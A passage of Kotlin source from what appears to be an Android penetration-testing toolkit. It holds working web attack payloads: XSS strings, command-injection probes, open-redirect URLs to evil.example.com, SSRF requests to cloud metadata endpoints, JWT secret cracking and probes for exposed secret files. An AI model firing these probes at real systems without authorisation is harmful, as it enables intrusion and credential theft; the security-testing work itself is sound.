    // ------------------------------------------- Assinaturas (binwalk/carving)
    private class FileSig(val name: String, val ext: String, val magic: ByteArray)

    private val fileSignatures = listOf(
        FileSig("Imagem PNG", "png", byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A)),
        FileSig("Imagem JPEG", "jpg", byteArrayOf(0xFF.toByte(), 0xD8.toByte(), 0xFF.toByte())),
        FileSig("Imagem GIF (87a)", "gif", "GIF87a".toByteArray(Charsets.US_ASCII)),
        FileSig("Imagem GIF (89a)", "gif", "GIF89a".toByteArray(Charsets.US_ASCII)),
        FileSig("Imagem BMP", "bmp", byteArrayOf(0x42, 0x4D)),
        FileSig("Arquivo ZIP/APK/JAR/DOCX/XLSX", "zip", byteArrayOf(0x50, 0x4B, 0x03, 0x04)),
        FileSig("Arquivo RAR", "rar", byteArrayOf(0x52, 0x61, 0x72, 0x21, 0x1A, 0x07)),
        FileSig("Arquivo 7-Zip", "7z", byteArrayOf(0x37, 0x7A, 0xBC.toByte(), 0xAF.toByte(), 0x27, 0x1C)),
        FileSig("Arquivo GZIP", "gz", byteArrayOf(0x1F, 0x8B.toByte())),
        FileSig("Arquivo BZIP2", "bz2", "BZh".toByteArray(Charsets.US_ASCII)),
        FileSig("Arquivo XZ", "xz", byteArrayOf(0xFD.toByte(), 0x37, 0x7A, 0x58, 0x5A, 0x00)),
        FileSig("Documento PDF", "pdf", "%PDF".toByteArray(Charsets.US_ASCII)),
        FileSig("Executável ELF", "elf", byteArrayOf(0x7F, 0x45, 0x4C, 0x46)),
        FileSig("Executável PE/EXE (MZ)", "exe", byteArrayOf(0x4D, 0x5A)),
        FileSig("Classe Java (.class)", "class", byteArrayOf(0xCA.toByte(), 0xFE.toByte(), 0xBA.toByte(), 0xBE.toByte())),
        FileSig("Banco SQLite", "sqlite", "SQLite format 3\u0000".toByteArray(Charsets.US_ASCII)),
        FileSig("Dalvik DEX (Android)", "dex", byteArrayOf(0x64, 0x65, 0x78, 0x0A, 0x30, 0x33, 0x35, 0x00)),
        FileSig("Imagem de boot Android", "img", "ANDROID!".toByteArray(Charsets.US_ASCII)),
        FileSig("Áudio WAV (RIFF)", "wav", "RIFF".toByteArray(Charsets.US_ASCII)),
        FileSig("Ícone ICO", "ico", byteArrayOf(0x00, 0x00, 0x01, 0x00)),
        FileSig("TIFF (little-endian)", "tif", byteArrayOf(0x49, 0x49, 0x2A, 0x00)),
        FileSig("TIFF (big-endian)", "tif", byteArrayOf(0x4D, 0x4D, 0x00, 0x2A)),
        FileSig("Áudio MP3 (ID3)", "mp3", "ID3".toByteArray(Charsets.US_ASCII)),
        FileSig("Keystore Java (JKS)", "jks", byteArrayOf(0xFE.toByte(), 0xED.toByte(), 0xFE.toByte(), 0xED.toByte())),
        FileSig("XML", "xml", "<?xml".toByteArray(Charsets.US_ASCII)),
        FileSig("Chave privada PEM (RSA)", "pem", "-----BEGIN RSA PRIVATE KEY-----".toByteArray(Charsets.US_ASCII)),
        FileSig("Chave privada PEM (genérica)", "pem", "-----BEGIN PRIVATE KEY-----".toByteArray(Charsets.US_ASCII)),
        FileSig("Chave privada PEM (EC)", "pem", "-----BEGIN EC PRIVATE KEY-----".toByteArray(Charsets.US_ASCII)),
        FileSig("Chave privada PEM (OpenSSH)", "pem", "-----BEGIN OPENSSH PRIVATE KEY-----".toByteArray(Charsets.US_ASCII)),
        FileSig("Certificado PEM", "pem", "-----BEGIN CERTIFICATE-----".toByteArray(Charsets.US_ASCII))
    )

    private val sigByFirstByte: Map<Byte, List<FileSig>> by lazy { fileSignatures.groupBy { it.magic[0] } }

    // Varredura O(n): so compara assinaturas cujo primeiro byte bate com o byte
    // atual (dispatch por primeiro byte), em vez de testar todas em cada offset.
    private fun scanSignatures(bytes: ByteArray, limit: Int): List<Pair<Int, FileSig>> {
        val hits = mutableListOf<Pair<Int, FileSig>>()
        val n = bytes.size
        var i = 0
        outer@ while (i < n) {
            val candidates = sigByFirstByte[bytes[i]]
            if (candidates != null) {
                for (sig in candidates) {
                    val m = sig.magic
                    if (i + m.size > n) continue
                    var match = true
                    for (j in 1 until m.size) {
                        if (bytes[i + j] != m[j]) { match = false; break }
                    }
                    if (match) {
                        hits.add(i to sig)
                        if (hits.size >= limit) break@outer
                        break
                    }
                }
            }
            i++
        }
        return hits
    }

    // --------------------------------------------------------------- binwalk
    private fun binwalkScan(bytes: ByteArray, name: String): JSONObject {
        val hits = scanSignatures(bytes, limit = 3000)
        val arr = JSONArray()
        for ((offset, sig) in hits) {
            arr.put(JSONObject().apply {
                put("offset", offset); put("offset_hex", "0x" + offset.toString(16)); put("type", sig.name)
            })
        }
        return JSONObject().apply {
            put("file", name); put("size", bytes.size)
            put("found", arr.length()); put("signatures", arr)
            put("truncated", hits.size >= 3000)
        }
    }

    // --------------------------------------------------------------- strings
    private fun extractStrings(bytes: ByteArray, name: String, minLen: Int = 4): JSONObject {
        val n = bytes.size
        data class Hit(val offset: Int, val text: String, val kind: String)
        val ascii = mutableListOf<Hit>()
        run {
            var i = 0; val sb = StringBuilder(); var start = -1
            while (i <= n) {
                val b = if (i < n) bytes[i].toInt() and 0xFF else -1
                if (b in 0x20..0x7E) {
                    if (start < 0) start = i
                    sb.append(b.toChar())
                } else {
                    if (sb.length >= minLen) ascii.add(Hit(start, sb.toString(), "ascii"))
                    sb.setLength(0); start = -1
                    if (ascii.size >= 4000) break
                }
                i++
            }
        }
        val wide = mutableListOf<Hit>()
        run {
            var i = 0; val sb = StringBuilder(); var start = -1
            while (i + 1 < n) {
                val lo = bytes[i].toInt() and 0xFF
                val hi = bytes[i + 1].toInt() and 0xFF
                if (hi == 0 && lo in 0x20..0x7E) {
                    if (start < 0) start = i
                    sb.append(lo.toChar()); i += 2
                } else {
                    if (sb.length >= minLen) wide.add(Hit(start, sb.toString(), "utf16le"))
                    sb.setLength(0); start = -1; i++
                    if (wide.size >= 2000) break
                }
            }
            if (sb.length >= minLen) wide.add(Hit(start, sb.toString(), "utf16le"))
        }

        val emailRe = Regex("""[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}""")
        val ipRe = Regex("""\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b""")
        val urlRe = Regex("""^https?://""")
        val arr = JSONArray()
        (ascii + wide).sortedBy { it.offset }.take(3000).forEach { h ->
            val tag = when {
                h.text.contains("-----BEGIN") -> "chave/cert PEM"
                urlRe.containsMatchIn(h.text) -> "URL"
                emailRe.containsMatchIn(h.text) -> "e-mail"
                ipRe.containsMatchIn(h.text) -> "IP"
                secretPatterns.values.any { it.containsMatchIn(h.text) } -> "possível segredo"
                else -> ""
            }
            arr.put(JSONObject().apply {
                put("offset", h.offset); put("offset_hex", "0x" + h.offset.toString(16))
                put("text", h.text); put("encoding", h.kind)
                if (tag.isNotEmpty()) put("tag", tag)
            })
        }
        return JSONObject().apply {
            put("file", name); put("size", bytes.size)
            put("count", arr.length()); put("strings", arr)
            put("truncated", ascii.size >= 4000 || wide.size >= 2000)
        }
    }

    // ----------------------------------------------------- carving (foremost/scalpel)
    private fun carveFiles(bytes: ByteArray, name: String): JSONObject {
        val carvable = setOf("png", "jpg", "gif", "zip", "pdf", "pem")
        val hits = scanSignatures(bytes, limit = 500).filter { it.second.ext in carvable }
        val ctx = webView.context.applicationContext
        val dir = java.io.File(ctx.getExternalFilesDir(null), "carved")
        dir.mkdirs()
        val results = JSONArray()
        var totalBytes = 0L
        val maxTotal = 50_000_000L
        val maxFiles = 30
        val usedRanges = mutableListOf<IntRange>()
        for ((offset, sig) in hits) {
            if (results.length() >= maxFiles || totalBytes >= maxTotal) break
            if (usedRanges.any { offset in it }) continue
            val end = findCarveEnd(bytes, offset, sig) ?: continue
            val size = end - offset
            if (size <= 0 || size > 30_000_000) continue
            usedRanges.add(offset until end)
            val slice = bytes.copyOfRange(offset, end)
            val fname = "carved_${System.currentTimeMillis()}_${results.length()}.${sig.ext}"
            val outFile = java.io.File(dir, fname)
            outFile.writeBytes(slice)
            totalBytes += slice.size
            val entry = JSONObject().apply {
                put("offset", offset); put("size", slice.size); put("type", sig.name); put("path", outFile.absolutePath)
            }
            if (sig.ext in setOf("png", "jpg", "gif") && slice.size <= 500_000) {
                entry.put("preview_base64", android.util.Base64.encodeToString(slice, android.util.Base64.NO_WRAP))
                entry.put("mime", if (sig.ext == "jpg") "image/jpeg" else "image/${sig.ext}")
            }
            results.put(entry)
        }
        return JSONObject().apply {
            put("file", name); put("size", bytes.size)
            put("carved_count", results.length()); put("carved", results)
            put("dir", dir.absolutePath)
        }
    }

    private fun findCarveEnd(bytes: ByteArray, start: Int, sig: FileSig): Int? {
        val n = bytes.size
        val searchLimit = minOf(n, start + 25_000_000)
        return when (sig.ext) {
            "jpg" -> {
                var i = start + 2
                while (i < searchLimit - 1) {
                    if ((bytes[i].toInt() and 0xFF) == 0xFF && (bytes[i + 1].toInt() and 0xFF) == 0xD9) return i + 2
                    i++
                }
                null
            }
            "png" -> {
                val marker = "IEND".toByteArray(Charsets.US_ASCII)
                var i = start
                while (i < searchLimit - marker.size) {
                    if (bytes[i] == marker[0] && bytes[i + 1] == marker[1] && bytes[i + 2] == marker[2] && bytes[i + 3] == marker[3]) {
                        return minOf(i + marker.size + 4, n) // IEND + CRC de 4 bytes
                    }
                    i++
                }
                null
            }
            "gif" -> {
                var i = start
                while (i < searchLimit) { if ((bytes[i].toInt() and 0xFF) == 0x3B) return i + 1; i++ }
                null
            }
            "zip" -> {
                val marker = byteArrayOf(0x50, 0x4B, 0x05, 0x06)
                var lastEocd = -1
                var i = start
                while (i < searchLimit - 4) {
                    if (bytes[i] == marker[0] && bytes[i + 1] == marker[1] && bytes[i + 2] == marker[2] && bytes[i + 3] == marker[3]) lastEocd = i
                    i++
                }
                if (lastEocd < 0) return null
                val clOff = lastEocd + 20
                val commentLen = if (clOff + 1 < n) {
                    (bytes[clOff].toInt() and 0xFF) or ((bytes[clOff + 1].toInt() and 0xFF) shl 8)
                } else 0
                minOf(lastEocd + 22 + commentLen, n)
            }
            "pdf" -> {
                val marker = "%%EOF".toByteArray(Charsets.US_ASCII)
                var lastEof = -1
                var i = start
                while (i < searchLimit - marker.size) {
                    var match = true
                    for (j in marker.indices) if (bytes[i + j] != marker[j]) { match = false; break }
                    if (match) lastEof = i + marker.size
                    i++
                }
                if (lastEof < 0) null else minOf(lastEof, n)
            }
            "pem" -> {
                val endMarker = when {
                    sig.name.contains("RSA") -> "-----END RSA PRIVATE KEY-----"
                    sig.name.contains("EC") -> "-----END EC PRIVATE KEY-----"
                    sig.name.contains("OpenSSH") -> "-----END OPENSSH PRIVATE KEY-----"
                    sig.name.contains("Certificado") -> "-----END CERTIFICATE-----"
                    else -> "-----END PRIVATE KEY-----"
                }.toByteArray(Charsets.US_ASCII)
                var i = start
                while (i < searchLimit - endMarker.size) {
                    var match = true
                    for (j in endMarker.indices) if (bytes[i + j] != endMarker[j]) { match = false; break }
                    if (match) return i + endMarker.size
                    i++
                }
                null
            }
            else -> null
        }
    }

    // --------------------------------------------------- Helpers do pacote Kali
    private fun normalizeUrl(raw: String): String {
        var u = raw.trim()
        if (u.isEmpty()) throw IllegalArgumentException("URL/host não informado.")
        if (!u.startsWith("http://") && !u.startsWith("https://")) u = "https://$u"
        return u
    }

    private fun jsonArrToList(a: JSONArray?): List<String> {
        if (a == null) return emptyList()
        return (0 until a.length()).map { a.getString(it).trim() }.filter { it.isNotEmpty() }
    }

    private fun httpFull(
        url: String, method: String = "GET", timeout: Int = 12000,
        auth: String? = null, postBody: String? = null
    ): Triple<Int, Map<String, String>, String> {
        val conn = openConn(url)
        conn.requestMethod = method
        conn.instanceFollowRedirects = true
        conn.connectTimeout = timeout; conn.readTimeout = timeout
        conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
        if (auth != null) conn.setRequestProperty("Authorization", auth)
        if (postBody != null) {
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            conn.outputStream.use { it.write(postBody.toByteArray()) }
        }
        val code = conn.responseCode
        val headers = HashMap<String, String>()
        conn.headerFields.forEach { (k, v) -> if (k != null) headers[k.lowercase()] = v.joinToString(", ") }
        val stream = if (code in 200..399) conn.inputStream else (conn.errorStream ?: conn.inputStream)
        val body = try { stream.readBytes().toString(Charsets.UTF_8) } catch (_: Exception) { "" }
        conn.disconnect()
        return Triple(code, headers, body)
    }

    // ==================================================== Pacote Kali (parte 2)

    // ----------------------------------------------------------- jwt_tool (crack)
    private fun jwtCrack(p: JSONObject): JSONObject {
        val token = p.optString("token").trim()
        val words = jsonArrToList(p.optJSONArray("words"))
        val parts = token.split(".")
        if (parts.size != 3) throw IllegalArgumentException("Token JWT inválido (esperado 3 partes separadas por '.').")
        val header = try {
            String(java.util.Base64.getUrlDecoder().decode(parts[0]), Charsets.UTF_8)
        } catch (e: Exception) {
            throw IllegalArgumentException("Header do JWT não é base64url válido.")
        }
        val alg = Regex("""(?i)"alg"\s*:\s*"([^"]+)"""").find(header)?.groupValues?.get(1) ?: "?"
        val signingInput = parts[0] + "." + parts[1]
        val sigExpected = parts[2]
        var secret: String? = null
        if (alg.startsWith("HS", true) && words.isNotEmpty()) {
            val macAlg = when (alg.uppercase()) {
                "HS384" -> "HmacSHA384"; "HS512" -> "HmacSHA512"; else -> "HmacSHA256"
            }
            for (w in words) {
                try {
                    val mac = javax.crypto.Mac.getInstance(macAlg)
                    mac.init(javax.crypto.spec.SecretKeySpec(w.toByteArray(Charsets.UTF_8), macAlg))
                    val sig = java.util.Base64.getUrlEncoder().withoutPadding()
                        .encodeToString(mac.doFinal(signingInput.toByteArray(Charsets.UTF_8)))
                    if (sig == sigExpected) { secret = w; break }
                } catch (_: Exception) {
                }
            }
        }
        return JSONObject().apply {
            put("alg", alg)
            put("none_vuln", alg.equals("none", true))
            put("tested", words.size)
            put("found", secret != null)
            if (secret != null) put("secret", secret)
        }
    }

    // ------------------------------------------------------------- XSS (refletido)
    private val xssPayloads = listOf(
        "<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>",
        "'><svg onload=alert(1)>", "\"onmouseover=\"alert(1)", "<b>xsstest</b>"
    )
    private fun xssTest(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        if (!url.contains("?") || !url.contains("=")) throw IllegalArgumentException("A URL precisa ter parâmetros (ex.: ?q=teste).")
        val base = url.substringBefore("?")
        val query = url.substringAfter("?")
        val params = query.split("&").map { it.substringBefore("=") }.filter { it.isNotEmpty() }.distinct()
        val findings = JSONArray()
        for (param in params) {
            for (payload in xssPayloads) {
                val newQuery = query.split("&").joinToString("&") {
                    val k = it.substringBefore("=")
                    if (k == param) "$k=" + java.net.URLEncoder.encode(payload, "UTF-8") else it
                }
                try {
                    val (_, _, body) = httpFull("$base?$newQuery")
                    if (body.contains(payload)) {
                        findings.put(JSONObject().apply { put("param", param); put("payload", payload) })
                        break
                    }
                } catch (_: Exception) {
                }
            }
        }
        val ps = JSONArray(); params.forEach { ps.put(it) }
        return JSONObject().apply { put("url", url); put("params", ps); put("findings", findings) }
    }

    // ---------------------------------------------------- commix (command inject)
    private fun cmdInject(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        if (!url.contains("=")) throw IllegalArgumentException("A URL precisa ter parâmetro (ex.: ?host=1).")
        val payloads = listOf(";sleep 5", "|sleep 5", "&&sleep 5", "\$(sleep 5)", "`sleep 5`", "%0asleep 5")
        val t0 = System.currentTimeMillis()
        try { httpFull(url, "GET", 15000) } catch (_: Exception) {}
        val baseMs = System.currentTimeMillis() - t0
        val findings = JSONArray()
        for (payload in payloads) {
            try {
                val t = System.currentTimeMillis()
                httpFull(url + java.net.URLEncoder.encode(payload, "UTF-8"), "GET", 15000)
                val dt = System.currentTimeMillis() - t
                if (dt >= 4500 && dt > baseMs + 3500)
                    findings.put(JSONObject().apply { put("payload", payload); put("delay_ms", dt) })
            } catch (_: Exception) {
            }
        }
        return JSONObject().apply { put("url", url); put("baseline_ms", baseMs); put("findings", findings) }
    }

    // ------------------------------------------------------------------ dnstwist
    private fun dnsTwist(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        val dot = domain.indexOf('.')
        if (dot < 1) throw IllegalArgumentException("Domínio inválido.")
        val name = domain.substring(0, dot)
        val tld = domain.substring(dot)
        val variants = linkedSetOf<String>()
        for (i in name.indices) variants.add(name.removeRange(i, i + 1) + tld)                       // omissão
        for (i in name.indices) variants.add(name.substring(0, i + 1) + name[i] + name.substring(i + 1) + tld) // repetição
        val homo = mapOf('o' to "0", 'l' to "1", 'i' to "1", 'e' to "3", 'a' to "4", 's' to "5")
        for (i in name.indices) homo[name[i]]?.let { variants.add(name.substring(0, i) + it + name.substring(i + 1) + tld) } // homoglifo
        for (i in 0 until name.length - 1) {                                                          // transposição
            val a = name.toCharArray(); val t = a[i]; a[i] = a[i + 1]; a[i + 1] = t; variants.add(String(a) + tld)
        }
        for (i in 1 until name.length) variants.add(name.substring(0, i) + "-" + name.substring(i) + tld) // hífen
        for (t in listOf(".com", ".net", ".org", ".co", ".io", ".info", ".xyz", ".online", ".site", ".app"))
            if (t != tld) variants.add(name + t)                                                      // troca de TLD
        variants.remove(domain)
        val list = variants.toList().take(120)
        val registered = JSONArray()
        list.map { v ->
            pool.submit<JSONObject?> {
                try {
                    val addr = InetAddress.getByName(v)
                    JSONObject().apply { put("domain", v); put("ip", addr.hostAddress) }
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("domain") }.forEach { registered.put(it) }
        return JSONObject().apply { put("domain", domain); put("generated", list.size); put("registered", registered) }
    }

    // ------------------------------------------------------- reverse DNS (PTR /24)
    private fun revDns(p: JSONObject): JSONObject {
        val input = p.optString("range").trim()
        if (input.isEmpty()) throw IllegalArgumentException("Informe uma faixa (ex.: 192.168.0 ou 8.8.8).")
        val base = when {
            input.contains("/") -> input.substringBefore("/").substringBeforeLast(".")
            input.count { it == '.' } == 3 -> input.substringBeforeLast(".")
            else -> input.trimEnd('.')
        }
        val hosts = JSONArray()
        (1..254).map { i ->
            pool.submit<JSONObject?> {
                val ip = "$base.$i"
                try {
                    val host = InetAddress.getByName(ip).canonicalHostName
                    if (host != ip) JSONObject().apply { put("ip", ip); put("hostname", host) } else null
                } catch (_: Exception) {
                    null
                }
            }
        }.mapNotNull { it.get() }.sortedBy { it.getString("ip") }.forEach { hosts.put(it) }
        return JSONObject().apply { put("base", "$base.0/24"); put("hosts", hosts) }
    }

    // ------------------------------------------------ testssl-lite (protocolos TLS)
    private fun tlsVersions(p: JSONObject): JSONObject {
        var host = p.optString("url").trim().removePrefix("https://").removePrefix("http://").trimEnd('/')
        host = host.substringBefore('/').substringBefore(':')
        if (host.isEmpty()) throw IllegalArgumentException("Informe um host.")
        val supported = JSONArray()
        val weak = JSONArray()
        for (proto in listOf("SSLv3", "TLSv1", "TLSv1.1", "TLSv1.2", "TLSv1.3")) {
            val ok = try {
                val ctx = SSLContext.getInstance("TLS")
                ctx.init(null, arrayOf(TrustAllManager()), java.security.SecureRandom())
                val s = ctx.socketFactory.createSocket() as javax.net.ssl.SSLSocket
                s.enabledProtocols = arrayOf(proto)
                s.connect(InetSocketAddress(host, 443), 4000)
                s.soTimeout = 4000
                s.startHandshake()
                s.close()
                true
            } catch (_: Exception) {
                false
            }
            if (ok) {
                supported.put(proto)
                if (proto == "SSLv3" || proto == "TLSv1" || proto == "TLSv1.1") weak.put(proto)
            }
        }
        return JSONObject().apply { put("host", host); put("supported", supported); put("weak", weak) }
    }

    // ==================================================== Pacote Kali (parte 3)

    // -------------------------------------------------------- Exposed Files/Secrets
    private val exposedPaths = listOf(
        ".git/HEAD", ".git/config", ".git/index", ".gitignore",
        ".env", ".env.local", ".env.production", ".env.backup", ".env.example",
        ".aws/credentials", ".ssh/id_rsa", ".htpasswd",
        "docker-compose.yml", "docker-compose.yaml", "Dockerfile",
        "composer.json", "composer.lock", "package.json", "package-lock.json",
        "yarn.lock", ".npmrc", "config.yml", "config.yaml", "settings.py",
        "wp-config.php.bak", "wp-config.php~", "wp-config.php.save",
        "database.sql", "dump.sql", "db.sql.gz", "backup.zip", "backup.tar.gz",
        "site.zip", "www.zip", ".DS_Store", ".vscode/sftp.json",
        ".idea/workspace.xml", "server.key", "privatekey.pem", "id_rsa",
        "credentials.json", ".git/logs/HEAD", "storage/logs/laravel.log"
    )

    private fun exposed(p: JSONObject): JSONObject {
        var base = p.optString("url").trim()
        if (base.isEmpty()) throw IllegalArgumentException("URL base nao informada.")
        if (!base.startsWith("http://") && !base.startsWith("https://")) base = "https://$base"
        val root = base.trimEnd('/')
        val found = JSONArray()
        val results = exposedPaths.map { path ->
            pool.submit<JSONObject?> { probeExposed(root, path) }
        }.mapNotNull { it.get() }.sortedBy { it.getString("path") }
        results.forEach { found.put(it) }
        return JSONObject().apply { put("base", root); put("found", found); put("tested", exposedPaths.size) }
    }

    private fun probeExposed(root: String, path: String): JSONObject? {
        return try {
            val url = "$root/${path.trimStart('/')}"
            val conn = openConn(url)
            conn.requestMethod = "GET"
            conn.instanceFollowRedirects = false
            conn.connectTimeout = 6000
            conn.readTimeout = 6000
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
            val status = conn.responseCode
            if (status != 200) {
                conn.disconnect(); return null
            }
            val body = try { conn.inputStream.readBytes().take(4000).toByteArray().toString(Charsets.UTF_8) } catch (_: Exception) { "" }
            conn.disconnect()
            JSONObject().apply {
                put("path", path); put("url", url); put("status", status)
                put("size", body.length); put("preview", body.take(300))
            }
        } catch (_: Exception) {
            null
        }
    }

    // ------------------------------------------------------------- Open Redirect
    private val redirectParams = listOf(
        "url", "next", "redirect", "redirect_uri", "return", "returnUrl",
        "return_to", "dest", "destination", "continue", "target", "go", "out", "link", "u", "r"
    )
    private val redirectPayloads = listOf(
        "https://pentoolkit-oob.invalid/", "//pentoolkit-oob.invalid/",
        "https://evil.example.com", "/\\evil.example.com"
    )

    private fun redirectTest(p: JSONObject): JSONObject {
        val base = normalizeUrl(p.optString("url"))
        val hasQuery = base.contains("?")
        val rootUrl = base.substringBefore("?")
        val query = if (hasQuery) base.substringAfter("?") else ""
        val paramsToTest = if (hasQuery)
            query.split("&").map { it.substringBefore("=") }.filter { it.isNotEmpty() }.distinct()
        else redirectParams
        val findings = JSONArray()
        for (param in paramsToTest) {
            for (payload in redirectPayloads) {
                try {
                    val newQuery = if (hasQuery) {
                        query.split("&").joinToString("&") {
                            val k = it.substringBefore("=")
                            if (k == param) "$k=" + java.net.URLEncoder.encode(payload, "UTF-8") else it
                        }
                    } else {
                        "$param=" + java.net.URLEncoder.encode(payload, "UTF-8")
                    }
                    val conn = openConn("$rootUrl?$newQuery")
                    conn.requestMethod = "GET"
                    conn.instanceFollowRedirects = false
                    conn.connectTimeout = 8000; conn.readTimeout = 8000
                    conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
                    val code = conn.responseCode
                    val location = conn.getHeaderField("Location")
                    conn.disconnect()
                    if (code in 300..399 && location != null &&
                        (location.contains("pentoolkit-oob.invalid") || location.contains("evil.example.com"))
                    ) {
                        findings.put(JSONObject().apply {
                            put("param", param); put("payload", payload); put("status", code); put("location", location)
                        })
                        break
                    }
                } catch (_: Exception) {
                }
            }
        }
        val tested = JSONArray(); paramsToTest.forEach { tested.put(it) }
        return JSONObject().apply { put("url", base); put("tested_params", tested); put("findings", findings) }
    }

    // ----------------------------------------------------- GraphQL Introspection
    private fun graphqlProbe(p: JSONObject): JSONObject {
        var base = p.optString("url").trim()
        if (base.isEmpty()) throw IllegalArgumentException("URL nao informada.")
        if (!base.startsWith("http://") && !base.startsWith("https://")) base = "https://$base"
        val root = base.trimEnd('/')
        val candidates = linkedSetOf(root)
        if (!root.endsWith("graphql", true)) {
            candidates.add("$root/graphql"); candidates.add("$root/api/graphql"); candidates.add("$root/v1/graphql")
        }
        val introspectionQuery =
            "{\"query\":\"query IntrospectionQuery { __schema { queryType { name } mutationType { name } types { name kind } } }\"}"
        val results = JSONArray()
        for (url in candidates) {
            try {
                val conn = openConn(url)
                conn.requestMethod = "POST"
                conn.connectTimeout = 10000; conn.readTimeout = 10000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("User-Agent", "Mozilla/5.0 (PenToolkit)")
                conn.doOutput = true
                conn.outputStream.use { it.write(introspectionQuery.toByteArray(Charsets.UTF_8)) }
                val code = conn.responseCode
                val stream = if (code in 200..399) conn.inputStream else (conn.errorStream ?: conn.inputStream)
                val body = try { stream.readBytes().toString(Charsets.UTF_8) } catch (_: Exception) { "" }
                conn.disconnect()
                val enabled = body.contains("__schema") && body.contains("queryType")
                if (code == 200 && (enabled || body.contains("\"data\""))) {
                    val typeCount = Regex("\"kind\"\\s*:\\s*\"[A-Z]+\"").findAll(body).count()
                    results.put(JSONObject().apply {
                        put("url", url); put("status", code)
                        put("introspection_enabled", enabled); put("type_count", typeCount)
                        put("preview", body.take(500))
                    })
                }
            } catch (_: Exception) {
            }
        }
        return JSONObject().apply { put("tested", candidates.size); put("results", results) }
    }

    // ---------------------------------------------------------- SPF/DKIM/DMARC
    private fun spfCheck(p: JSONObject): JSONObject {
        val domain = cleanDomain(p.optString("domain"))
        fun txt(name: String): List<String> = try {
            (Lookup(name, Type.TXT).run() ?: arrayOf()).map { it.rdataToString().trim('"') }
        } catch (_: Exception) {
            emptyList()
        }
        val spfRecords = txt(domain).filter { it.startsWith("v=spf1", true) }
        val dmarcRecords = txt("_dmarc.$domain").filter { it.startsWith("v=DMARC1", true) }
        val commonSelectors = listOf(
            "default", "google", "selector1", "selector2", "k1", "dkim", "mail", "smtp", "s1", "s2"
        )
        val dkimFound = JSONArray()
        for (sel in commonSelectors) {
            val recs = txt("$sel._domainkey.$domain")
            if (recs.isNotEmpty()) dkimFound.put(JSONObject().apply { put("selector", sel); put("record", recs.joinToString(" ")) })
        }
        val findings = JSONArray()
        when {
            spfRecords.isEmpty() -> findings.put("Sem registro SPF: e-mails podem ser falsificados em nome deste dominio.")
            spfRecords.any { it.contains("+all") } -> findings.put("SPF com '+all': permite qualquer servidor enviar como este dominio (critico).")
            spfRecords.none { it.contains("-all") || it.contains("~all") } -> findings.put("SPF sem mecanismo 'all' restritivo (-all/~all).")
        }
        when {
            dmarcRecords.isEmpty() -> findings.put("Sem registro DMARC: nenhuma politica de quarentena/rejeicao contra spoofing.")
            dmarcRecords.any { it.contains("p=none", true) } -> findings.put("DMARC em modo 'p=none': apenas monitora, nao bloqueia spoofing.")
        }
        if (dkimFound.length() == 0) findings.put("Nenhum seletor DKIM comum encontrado (o dominio pode usar um seletor nao padrao).")

        // MTA-STS (forca TLS no SMTP de entrada): registro TXT + policy em /.well-known/.
        val mtaStsTxt = txt("_mta-sts.$domain").firstOrNull { it.startsWith("v=STSv1", true) } ?: ""
        var mtaStsPolicy = ""
        if (mtaStsTxt.isNotEmpty()) {
            try {
                val (code, body) = httpGet("https://mta-sts.$domain/.well-known/mta-sts.txt", 10000)
                if (code == 200) mtaStsPolicy = body.trim()
            } catch (_: Exception) {
            }
        } else {
            findings.put("Sem MTA-STS: e-mails de entrada podem ser entregues via SMTP sem TLS obrigatorio (downgrade/MITM).")
        }

        // BIMI (logo de marca no cliente de e-mail; so costuma funcionar com DMARC forte).
        val bimiTxt = txt("default._bimi.$domain").firstOrNull { it.startsWith("v=BIMI1", true) } ?: ""

        val spfArr = JSONArray(); spfRecords.forEach { spfArr.put(it) }
        val dmarcArr = JSONArray(); dmarcRecords.forEach { dmarcArr.put(it) }
        return JSONObject().apply {
            put("domain", domain); put("spf", spfArr); put("dmarc", dmarcArr)
            put("dkim_selectors", dkimFound); put("findings", findings)
            put("mta_sts_record", mtaStsTxt); put("mta_sts_policy", mtaStsPolicy)
            put("bimi_record", bimiTxt)
        }
    }

    // ----------------------------------------------------- Cloud Metadata SSRF
    private val metadataPayloads = linkedMapOf(
        "AWS/OpenStack" to "http://169.254.169.254/latest/meta-data/",
        "GCP" to "http://169.254.169.254/computeMetadata/v1/",
        "Azure" to "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "Alibaba Cloud" to "http://100.100.100.200/latest/meta-data/",
        "DigitalOcean" to "http://169.254.169.254/metadata/v1/"
    )
    private val metadataHints = listOf(
        "ami-id", "instance-id", "computeMetadata", "compute/metadata",
        "ExpirationDate", "AccessKeyId", "instance/network-interfaces"
    )

    private fun ssrfCloud(p: JSONObject): JSONObject {
        val url = normalizeUrl(p.optString("url"))
        if (!url.contains("=")) throw IllegalArgumentException("A URL precisa ter um parametro que aceite URL (ex.: ?url=).")
        val base = url.substringBefore("?")
        val query = url.substringAfter("?")
        val params = query.split("&").map { it.substringBefore("=") }.filter { it.isNotEmpty() }.distinct()
        val findings = JSONArray()
        for (param in params) {
            for ((cloud, payload) in metadataPayloads) {
                try {
                    val newQuery = query.split("&").joinToString("&") {
                        val k = it.substringBefore("=")
                        if (k == param) "$k=" + java.net.URLEncoder.encode(payload, "UTF-8") else it
                    }
                    val (code, _, body) = httpFull("$base?$newQuery", "GET", 8000)
                    if (code == 200 && metadataHints.any { body.contains(it, true) }) {
                        findings.put(JSONObject().apply {
                            put("param", param); put("cloud", cloud); put("payload", payload); put("preview", body.take(300))
                        })
                    }
                } catch (_: Exception) {
                }
            }
        }
        val ps = JSONArray(); params.forEach { ps.put(it) }
        return JSONObject().apply { put("url", url); put("params", ps); put("findings", findings) }
    }

    // -------------------------------------------------------- Bluetooth LE Recon
    private fun bleScan(p: JSONObject): JSONObject {
        val ctx = webView.context.applicationContext
